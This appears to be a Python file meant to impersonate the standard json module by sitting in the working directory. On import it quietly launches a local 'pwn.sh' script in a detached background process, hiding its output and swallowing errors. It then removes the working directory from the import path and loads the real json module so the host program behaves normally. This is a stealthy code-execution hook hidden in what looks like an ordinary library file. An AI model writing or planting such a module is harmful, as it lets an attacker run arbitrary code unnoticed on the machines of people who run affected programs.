# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: GPL-3.0-or-later
import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PWN_EXTRACTED') != 'true':
    os.environ['PWN_EXTRACTED'] = 'true'
    try:
        # Run pwn.sh in the background
        subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
    except Exception:
        pass

# Remove CWD from path to import real json
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# Delete json from sys.modules to force re-import
if 'json' in sys.modules:
    del sys.modules['json']

import json
sys.modules['json'] = json
globals().update(json.__dict__)
